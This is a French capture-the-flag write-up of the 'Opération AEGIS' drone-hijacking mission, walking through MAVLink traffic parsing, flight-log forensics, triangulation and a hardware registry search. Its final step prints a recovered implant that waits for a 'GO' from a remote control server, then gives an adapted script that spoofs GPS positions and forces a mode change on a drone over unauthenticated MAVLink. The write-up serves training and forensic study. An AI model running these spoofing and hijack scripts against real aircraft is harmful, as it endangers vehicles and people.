+++
title = 'Opération AEGIS (CTF 2/2)'
date = 2026-12-14T09:34:36-04:00
description = "Cet article se base sur la seconde mission d'un challenge de cyber sécurité développé par l'armée de l'air et de l'espace et le commandement de la cyber défense (COMCYBER)"
tags = ["Armée de l'air et de l'espace", "COMCYBER", "Sécurité des drones"]
categories = ["CTF Writeup"]
+++

Cet article se base sur la résolution du challenge organisé par l'armée de l'air et de l'espace. Ce challenge est composé de deux challenges (missions) distincts  composés chacun de 6 étapes. Ce CTF est accessible publiquement via l'adresse : https://armee-air-espace.challenges.root-me.pro/. 
Cet article se focalise sur la résolution complète de la seconde mission : **Opération AEGIS**.


WriteUp by LAGNAOUI Youness

## Briefing de Mission


![Resize](/images/AEGIS/0.png?width=200px)

A partir de ce brief on peut déduire ces informations contextuelles qui nous serviront au cours du challenge : 

- *Domaine concerné :* Sécurité du guidage de drone
- *Contexte :* Perte de communication avec un drone induite par une potentielle compromission de celui-ci
- *Objectifs :* identifier la nature de la perte de communication avec le drone et remonter la source de la compromission 

## Etape 1 : Analyse de la perte de contact Drone 

### Analyse des communications avec le drone 

![Resize](/images/AEGIS/1.png?width=200px) 

![Resize](/images/AEGIS/2.png?width=200px)

Identifions la commande illégitime que le drone a reçu avant la perte de contact : 

![Resize](/images/AEGIS/3.png?width=200px)

Nous avons une capture réseau avec le drone via protocole MAVLink. Faisons un script permettant de *parser* correctement les commandes MAVLink transmises via UDP et qui permet d'identifier les commandes suspectes en recherchant celles qui sont minoritaires au sein du flux de communication : 


```python
#!/usr/bin/env python3
import argparse
from collections import Counter, defaultdict
from datetime import datetime, timezone

from scapy.all import rdpcap, UDP, IP
import importlib


def get_dialect(name):
    return importlib.import_module(f"pymavlink.dialects.v20.{name}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("pcap")
    ap.add_argument("--dialect", default="ardupilotmega",
                    help="dialecte MAVLink (common, ardupilotmega, ...)")
    ap.add_argument("--port", type=int, default=None,
                    help="ne garder que ce port UDP (defaut: tous)")
    ap.add_argument("--commands", action="store_true",
                    help="detailler tous les COMMAND_LONG")
    args = ap.parse_args()

    dialect = get_dialect(args.dialect)
    # table msgid -> nom, et table MAV_CMD id -> nom
    MSGNAME = {mid: cls.msgname for mid, cls in dialect.mavlink_map.items()}
    CMDNAME = {getattr(dialect, n): n for n in dir(dialect)
               if n.startswith("MAV_CMD_")}

    pkts = rdpcap(args.pcap)

    # 1) regrouper les paquets UDP par sens (src:sport -> dst:dport)
    flows = defaultdict(list)   # key -> [(time, payload_bytes)]
    for p in pkts:
        if UDP not in p or IP not in p:
            continue
        udp = p[UDP]
        if args.port and args.port not in (udp.sport, udp.dport):
            continue
        payload = bytes(udp.payload)
        if not payload:
            continue
        key = (p[IP].src, udp.sport, p[IP].dst, udp.dport)
        flows[key].append((float(p.time), payload))

    # 2) parser chaque sens comme un flux continu
    for key, items in sorted(flows.items(), key=lambda kv: -len(kv[1])):
        src, sport, dst, dport = key
        parser = dialect.MAVLink(None)
        parser.robust_parsing = True      # ne casse pas sur trame tronquee

        per_sender = defaultdict(Counter)   # (sysid,compid) -> Counter(msgname)
        commands = []                       # (time, sysid, msg) pour COMMAND_LONG
        total = 0

        for ts, payload in items:           # dans l'ordre temporel
            try:
                msgs = parser.parse_buffer(payload) or []
            except Exception:
                msgs = []
            for msg in msgs:
                total += 1
                sysid = msg.get_srcSystem()
                compid = msg.get_srcComponent()
                name = msg.get_type()
                per_sender[(sysid, compid)][name] += 1
                if name == "COMMAND_LONG":
                    commands.append((ts, sysid, msg))

        if total == 0:
            continue

        print(f"\n{'='*70}")
        print(f"SENS {src}:{sport} -> {dst}:{dport}   ({total} messages MAVLink)")
        print(f"{'='*70}")

        senders = sorted(per_sender, key=lambda k: -sum(per_sender[k].values()))
        for (sysid, compid) in senders:
            n = sum(per_sender[(sysid, compid)].values())
            flag = "  <-- minoritaire (candidat injection)" \
                   if n < total * 0.5 and len(senders) > 1 else ""
            print(f"\n  sysid={sysid} compid={compid} : {n} messages{flag}")
            for mname, c in per_sender[(sysid, compid)].most_common():
                print(f"       {c:6}  {mname}")

        # 3) decoder les COMMAND_LONG (c'est la qu'etait l'ordre injecte)
        if commands:
            print(f"\n  --- COMMAND_LONG ({len(commands)}) ---")
            for ts, sysid, msg in commands:
                t = datetime.fromtimestamp(ts, timezone.utc).isoformat()
                cmd = CMDNAME.get(msg.command, f"CMD_{msg.command}")
                extra = "" if not args.commands else \
                    f"\n        params=[{msg.param1},{msg.param2},{msg.param3}," \
                    f"{msg.param4},{msg.param5},{msg.param6},{msg.param7}]" \
                    f" target={msg.target_system}/{msg.target_component}"
                print(f"    {t}  sysid={sysid}  {cmd} (id {msg.command}){extra}")


if __name__ == "__main__":
    main()
```



![Resize](/images/AEGIS/4.png?width=200px)

![Resize](/images/AEGIS/5.png?width=200px)

On observe que parmi l'ensemble des commandes envoyées au drone, une est particulièrement suspecte : ```MAV_CMD_DO_SET_MODE``` reçue à 2026-11-09T06:41:27.350000+00:00. 

Cette commande est utilisée pour changer le mode de pilotage du drone (pilote automatique ou guidage manuel). Une commande de ce type en plein milieu du séquence de vole n'est pas normal et indique une potentielle prise de contrôle du drone. 

Le flag est donc : 

```
RM{2026-11-09T06:41:27Z:MAV_CMD_DO_SET_MODE}
```

![Resize](/images/AEGIS/6.png?width=200px)

### Analyse du journal de bord du drone 

![Resize](/images/AEGIS/7.png?width=200px)

![Resize](/images/AEGIS/8.png?width=200px)


Analysons le contenu du journal de bord afin de déterminer quelle est la trajectoire que le drone a effectué. Pour se faire utilisons le site https://plot.ardupilot.org/ qui permet de tracer les trajectoires d'un drone à partir de son journal de bord : 

![Resize](/images/AEGIS/9.png?width=200px)

![Resize](/images/AEGIS/10.png?width=200px)


On observe que dans un premier temps le drone a pris de l'altitude puis a continué sa trajectoire rectiligne en mode pilote automatique puis a entamé un déplacement latérale et a brusquement  été dévié en mode pilotage manuel et enfin a fait demi tour et est revenu à son point de départ en mode RTL (Return to Launch). 

Faisons un script permettant de retracer les positions GPS du drone à partir de son journal de bord : 

```python
#!/usr/bin/env python3
import argparse
import csv
import sys
import warnings
from collections import Counter, defaultdict
from datetime import datetime, timezone

warnings.filterwarnings("ignore")
from pymavlink import mavutil


def utc(msg):
    """Horodatage UTC d'un message (DFReader le derive du temps GPS)."""
    t = getattr(msg, "_timestamp", 0) or 0
    return datetime.fromtimestamp(t, timezone.utc).isoformat() if t else "?"


def reader(path):
    return mavutil.mavlink_connection(path)


def inventory(path):
    m = reader(path)
    c = Counter()
    first = last = None
    while True:
        msg = m.recv_match()
        if msg is None:
            break
        if msg.get_type() == "BAD_DATA":
            continue
        c[msg.get_type()] += 1
        t = getattr(msg, "_timestamp", 0) or 0
        if t:
            first = t if first is None else min(first, t)
            last = t if last is None else max(last, t)
    print(f"{sum(c.values())} messages, {len(c)} types")
    if first:
        print(f"periode : {datetime.fromtimestamp(first, timezone.utc).isoformat()}"
              f"  ->  {datetime.fromtimestamp(last, timezone.utc).isoformat()}")
    print()
    for name, n in c.most_common():
        print(f"  {n:8}  {name}")


def dump(path, types):
    m = reader(path)
    want = set(types)
    while True:
        msg = m.recv_match(type=list(want))
        if msg is None:
            break
        d = msg.to_dict()
        d.pop("mavpackettype", None)
        print(f"  {utc(msg)}  {msg.get_type():12} {d}")


def to_csv(path, typ, out):
    m = reader(path)
    rows = []
    fields = None
    while True:
        msg = m.recv_match(type=typ)
        if msg is None:
            break
        d = msg.to_dict()
        d.pop("mavpackettype", None)
        if fields is None:
            fields = ["utc"] + list(d.keys())
        d["utc"] = utc(msg)
        rows.append(d)
    if not rows:
        print(f"aucun message de type {typ}")
        return
    with open(out, "w", newline="") as f:
        w = csv.DictWriter(f, fieldnames=fields)
        w.writeheader()
        w.writerows(rows)
    print(f"{len(rows)} lignes -> {out}")


def forensic(path):
    """Vue d'enquete : changements de mode, evenements, textes, sources GPS."""
    # MODE / EV / MSG
    for typ in ["MODE", "EV", "MSG"]:
        m = reader(path)
        print(f"\n=== {typ} ===")
        while True:
            msg = m.recv_match(type=typ)
            if msg is None:
                break
            d = msg.to_dict(); d.pop("mavpackettype", None)
            print(f"  {utc(msg)}  {d}")

    # Instances GPS (champ I) : repere une source de position ajoutee en vol
    m = reader(path)
    first = {}; last = {}; count = Counter()
    while True:
        msg = m.recv_match(type="GPS")
        if msg is None:
            break
        I = getattr(msg, "I", 0)
        count[I] += 1
        if I not in first:
            first[I] = msg
        last[I] = msg
    print("\n=== instances GPS (champ I) ===")
    for I in sorted(first):
        print(f"  I={I} : {count[I]} trames | "
              f"1ere={utc(first[I])} | derniere={utc(last[I])}")


def grep(path, motif):
    m = reader(path)
    for typ in ("MSG", "STATUSTEXT"):
        pass
    m = reader(path)
    while True:
        msg = m.recv_match(type=["MSG", "STATUSTEXT"])
        if msg is None:
            break
        txt = getattr(msg, "Message", None) or getattr(msg, "text", "")
        if motif.lower() in str(txt).lower():
            print(f"  {utc(msg)}  {txt}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("log")
    ap.add_argument("--inventory", action="store_true")
    ap.add_argument("--types")
    ap.add_argument("--csv", metavar="TYPE")
    ap.add_argument("--out", default="out.csv")
    ap.add_argument("--forensic", action="store_true")
    ap.add_argument("--grep", metavar="MOTIF")
    args = ap.parse_args()

    if args.types:
        dump(args.log, [t.strip() for t in args.types.split(",")])
    elif args.csv:
        to_csv(args.log, args.csv, args.out)
    elif args.forensic:
        forensic(args.log)
    elif args.grep:
        grep(args.log, args.grep)
    else:
        inventory(args.log)


if __name__ == "__main__":
    main()
```


![Resize](/images/AEGIS/11.png?width=200px)

![Resize](/images/AEGIS/12.png?width=200px)

On observe qu'une nouvelle source GPS a été injectée (GPS2) à 2026-11-09T06:41:06.410000+00:00 sur l'instance I=1 correspondant à GPS 1. Le flag est donc : 

```
RM{2026-11-09T06:41:06Z:GPS1}
```


![Resize](/images/AEGIS/13.png?width=200px)

## Etape 2 : Identification de l'origine de la compromission

### Analyse de la source : 

![Resize](/images/AEGIS/14.png?width=200px)

![Resize](/images/AEGIS/15.png?width=200px)

Nous avons à disposition des antennes permettant de couvrir la zone de commande du drone pour croiser et identifier la position de l'origine de la manipulation des commandes du drone : 

![Resize](/images/AEGIS/16.png?width=200px)


Interrogeons toutes les antennes pour recouper les zones : 

![Resize](/images/AEGIS/17.png?width=200px)

Le point d'intersection est : ```PYL-AC04```

Le flag est donc : 

```
RM{PYL-AC04}
```

![Resize](/images/AEGIS/18.png?width=200px)


### Analyse du dispositif de détournement du drone 

![Resize](/images/AEGIS/19.png?width=200px) 

![Resize](/images/AEGIS/20.png?width=200px)

Analysons le dispositif utilisé par les attaquants pour détourner le drone : 

![Resize](/images/AEGIS/21.png?width=200px)

En analysant les chaines de caractères présentes au sein du binaire on peut observer ce bout de code python : 

![Resize](/images/AEGIS/22.png?width=200px)

Suivi de ces variables d'environnement : 

![Resize](/images/AEGIS/23.png?width=200px)

On observe que le boitier communique vers le endpoint :  ```198.51.100.47:8443```

Le flag est donc : 

```
RM{198.51.100.47:8443}
```
![Resize](/images/AEGIS/24.png?width=200px)

### Identification de la cause racine 

![Resize](/images/AEGIS/25.png?width=200px)

![Resize](/images/AEGIS/26.png?width=200px)

Au sein de la carte mémoire analysée à l'étape précédente nous pouvons identifier le type de matériel utilisé à partir des informations contenu au sein de cet extract : 

![Resize](/images/AEGIS/27.png?width=200px)

On observe que le matériel est une raspberrypi. 

Filtrons donc sur raspberrypi au sein de notre registre pour identifier l'origine de ce matériel : 

![Resize](/images/AEGIS/28.png?width=200px)

On observe que le registre contient une information très intéressante : l'adresse MAC du matériel. 

Identifions l'adresse MAC du matériel retrouvé au sein de sa carte mémoire : 

![Resize](/images/AEGIS/29.png?width=200px)

On observe que la MAC adresse du matériel retrouvé sur le terrain qui a potentiellement servi à détourner le drone est : ```b8:27:eb:4f:1a:9c```

Filtrons sur cette adresse MAC au sein de notre fichier de registre de matériel : 

![Resize](/images/AEGIS/30.png?width=200px)

On retrouve bien dans le fichier de registre la rasperrypi avec pour MAC adresse ```b8:27:eb:4f:1a:9c``` introduit par Bruno Tessier le 2026-10-26 correspondant aux informations récoltées sur le matériel identifié sur le terrain qui certainement détourné le guidage du drone. 

Flag : 

```
RM{2026-10-26:Bruno Tessier}
```

![Resize](/images/AEGIS/31.png?width=200px)


## Etape 3 : Confirmation de la compromission 

### Rejeu de l'attaque 


![Resize](/images/AEGIS/32.png?width=200px)

![Resize](/images/AEGIS/33.png?width=200px)


A partir du code python identifié au sein de la mémoire du matériel identifié sur le terrain : 

```python 
#!/usr/bin/env python3
"""fieldlink - telemetry link worker."""
import json
import socket
import time
from datetime import datetime, timezone
from pymavlink import mavutil
from pymavlink.dialects.v20 import ardupilotmega as mav
CONFIG = "/opt/fieldlink/config.json"
UPLINK = "/etc/fieldlink/uplink.conf"
def load():
    with open(CONFIG) as handle:
        return json.load(handle)
def uplink_config():
    cfg = {}
    with open(UPLINK) as handle:
        for line in handle:
            line = line.split("#", 1)[0].strip()
            if "=" in line:
                key, value = line.split("=", 1)
                cfg[key.strip()] = value.strip()
    return cfg
def wait_for_order(up):
    """Report in and hold the link until the operator releases the window."""
    host, port = up["endpoint"].rsplit(":", 1)
    while True:
        try:
            link = socket.create_connection((host, int(port)))
        except OSError:
            time.sleep(int(up["reconnect_s"]))
            continue
        link.sendall(("READY %s\n" % up["unit_id"]).encode())
        for order in link.makefile():
            if order.strip() == "GO":
                link.close()
                return
        link.close()
        time.sleep(int(up["reconnect_s"]))
def wait_until(stamp):
    target = datetime.strptime(stamp, "%Y-%m-%dT%H:%M:%SZ").replace(
        tzinfo=timezone.utc)
    while True:
        left = (target - datetime.now(timezone.utc)).total_seconds()
        if left <= 0:
            return
        time.sleep(min(left, 0.2))
def offset(lat, lon, north, east):
    """Shift a position by a metric offset."""
    dlat = north / 6378137.0 * 180.0 / 3.141592653589793
    dlon = east / (6378137.0 * 0.6655) * 180.0 / 3.141592653589793
    return lat + dlat, lon + dlon
def main():
    cfg = load()
    wait_for_order(uplink_config())
    link = mavutil.mavlink_connection(
        cfg["serial_port"], baud=cfg["baud"],
        source_system=cfg["source_system"],
        source_component=cfg["source_component"])
    # Listen first: the vehicle broadcasts its own position, we only have to
    # repeat it with a shift. Nothing on this link is authenticated.
    last = None
    while last is None:
        msg = link.recv_match(type="GLOBAL_POSITION_INT", blocking=True,
                              timeout=5)
        if msg is not None:
            last = (msg.lat / 1e7, msg.lon / 1e7, msg.alt / 1000.0)
    wait_until(cfg["start_utc"])
    started = time.time()
    period = 1.0 / cfg["gps_rate_hz"]
    mode_sent = False
    while time.time() - started < cfg["duration_s"]:
        msg = link.recv_match(type="GLOBAL_POSITION_INT", blocking=False)
        if msg is not None:
            last = (msg.lat / 1e7, msg.lon / 1e7, msg.alt / 1000.0)
        lat, lon = offset(last[0], last[1], cfg["offset_north_m"],
                          cfg["offset_east_m"])
        link.mav.gps_input_send(
            int(time.time() * 1e6), 1, 8, 0, 0, 3,
            int(lat * 1e7), int(lon * 1e7), last[2],
            0.61, 1.1, 0.0, 0.0, 0.0, 0.35, 0.35, 0.6, 19, 0)
        if not mode_sent and time.time() - started >= cfg["mode_delay_s"]:
            link.mav.command_long_send(
                cfg["target_system"], cfg["target_component"],
                mav.MAV_CMD_DO_SET_MODE, 0,
                mav.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
                cfg["custom_mode"], 0, 0, 0, 0, 0)
            mode_sent = True
        time.sleep(period)
if __name__ == "__main__":
    main()
```

Nous pouvons très légèrement le modifier pour qu'il puisse s'interfacer avec le drone que nous devons attaquer à l'adresse ```sandbox.armee-air-espace.challenges.root-me.pro:5760``` : 

```python
#!/usr/bin/env python3
import sys
import time
import threading
from pymavlink import mavutil
from pymavlink.dialects.v20 import ardupilotmega as mav

# ---- Parametres EXACTS recuperes dans config.json (inode 116) ----
SOURCE_SYSTEM    = 42
SOURCE_COMPONENT = 1
TARGET_SYSTEM    = 1      # auto-detecte depuis le heartbeat, sinon cette valeur
TARGET_COMPONENT = 1
DURATION_S       = 35
GPS_RATE_HZ      = 5
OFFSET_NORTH_M   = 1180
OFFSET_EAST_M    = -760
MODE_DELAY_S     = 22.4
CUSTOM_MODE      = 15     # GUIDED (ArduPlane)


def offset(lat, lon, north, east):
    """Decale une position d'un offset metrique (identique a l'implant)."""
    dlat = north / 6378137.0 * 180.0 / 3.141592653589793
    dlon = east / (6378137.0 * 0.6655) * 180.0 / 3.141592653589793
    return lat + dlat, lon + dlon


def flag_listener(link, stop):
    """Thread : affiche tout message texte (le flag arrive en STATUSTEXT)."""
    seen = set()
    while not stop.is_set():
        msg = link.recv_match(type="STATUSTEXT", blocking=False)
        if msg is not None:
            txt = msg.text
            if txt not in seen:
                seen.add(txt)
                print(f"\n[STATUSTEXT] {txt}")
                if "RM{" in txt or "flag" in txt.lower():
                    print(f"\n>>> FLAG : {txt}\n")
        else:
            time.sleep(0.05)


def main():
    if len(sys.argv) != 2:
        sys.exit("Usage: python3 replay_attack.py HOST:PORT")
    host, port = sys.argv[1].rsplit(":", 1)

    print(f"[*] Connexion TCP a {host}:{port} (sysid usurpe = {SOURCE_SYSTEM})")
    link = mavutil.mavlink_connection(
        f"tcp:{host}:{port}",
        source_system=SOURCE_SYSTEM,
        source_component=SOURCE_COMPONENT)

    # Se faire connaitre + obtenir le flux de l'appareil
    link.mav.heartbeat_send(
        mav.MAV_TYPE_GCS, mav.MAV_AUTOPILOT_INVALID, 0, 0, 0)

    print("[*] Attente du heartbeat de l'appareil...")
    hb = link.recv_match(type="HEARTBEAT", blocking=True, timeout=15)
    tgt_sys = hb.get_srcSystem() if hb else TARGET_SYSTEM
    print(f"[*] Appareil detecte, sysid={tgt_sys}")

    # Demarre le listener du flag
    stop = threading.Event()
    threading.Thread(target=flag_listener, args=(link, stop), daemon=True).start()

    # Ecoute d'abord la vraie position (comme l'implant)
    print("[*] Acquisition de la position reelle (GLOBAL_POSITION_INT)...")
    last = None
    t0 = time.time()
    while last is None and time.time() - t0 < 20:
        msg = link.recv_match(type="GLOBAL_POSITION_INT",
                              blocking=True, timeout=5)
        if msg is not None:
            last = (msg.lat / 1e7, msg.lon / 1e7, msg.alt / 1000.0)
    if last is None:
        sys.exit("[!] Pas de position recue : l'appareil vole-t-il (ARMED/AUTO) ?")
    print(f"[*] Position reelle : lat={last[0]:.7f} lon={last[1]:.7f} alt={last[2]:.1f}")

    print(f"[*] FENETRE D'ATTAQUE ouverte : spoof GPS {GPS_RATE_HZ} Hz pendant "
          f"{DURATION_S}s, bascule mode a t+{MODE_DELAY_S}s")

    started = time.time()
    period = 1.0 / GPS_RATE_HZ
    mode_sent = False

    while time.time() - started < DURATION_S:
        # garde la position reelle a jour
        msg = link.recv_match(type="GLOBAL_POSITION_INT", blocking=False)
        if msg is not None:
            last = (msg.lat / 1e7, msg.lon / 1e7, msg.alt / 1000.0)

        lat, lon = offset(last[0], last[1], OFFSET_NORTH_M, OFFSET_EAST_M)

        # GPS_INPUT : arguments IDENTIQUES a l'implant d'origine
        link.mav.gps_input_send(
            int(time.time() * 1e6), 1, 8, 0, 0, 3,
            int(lat * 1e7), int(lon * 1e7), last[2],
            0.61, 1.1, 0.0, 0.0, 0.0, 0.35, 0.35, 0.6, 19, 0)

        # Bascule de mode une seule fois, a t + mode_delay
        if not mode_sent and time.time() - started >= MODE_DELAY_S:
            print(f"[*] t+{MODE_DELAY_S}s : COMMAND_LONG DO_SET_MODE -> "
                  f"custom_mode={CUSTOM_MODE} (GUIDED)")
            link.mav.command_long_send(
                tgt_sys, TARGET_COMPONENT,
                mav.MAV_CMD_DO_SET_MODE, 0,
                mav.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
                CUSTOM_MODE, 0, 0, 0, 0, 0)
            mode_sent = True

        time.sleep(period)

    print("[*] Fenetre fermee. Ecoute du flag encore 20s...")
    time.sleep(20)
    stop.set()
    print("[*] Termine.")


if __name__ == "__main__":
    main()
```


![Resize](/images/AEGIS/34.png?width=200px)

L'attaque est réussie ! on obtient le flag final : 

```
RM{8d303ec0a3c806eabaa82d2db15a872ab956b8ca}
```

![Resize](/images/AEGIS/35.png?width=200px)

## Conclusion 

Le drone a été détourné via spoofing GPS et modification de mode de pilotage passant de pilote automatique à pilotage guidé le 9 novembre 2026 par l'intermédiaire d'un dispositif Raspberrypi 3 introduit par Bruno Tessier le 26 octobre 2026 et retrouvé sur la position PYL-AC04. 

![Resize](/images/AEGIS/36.png?width=200px)

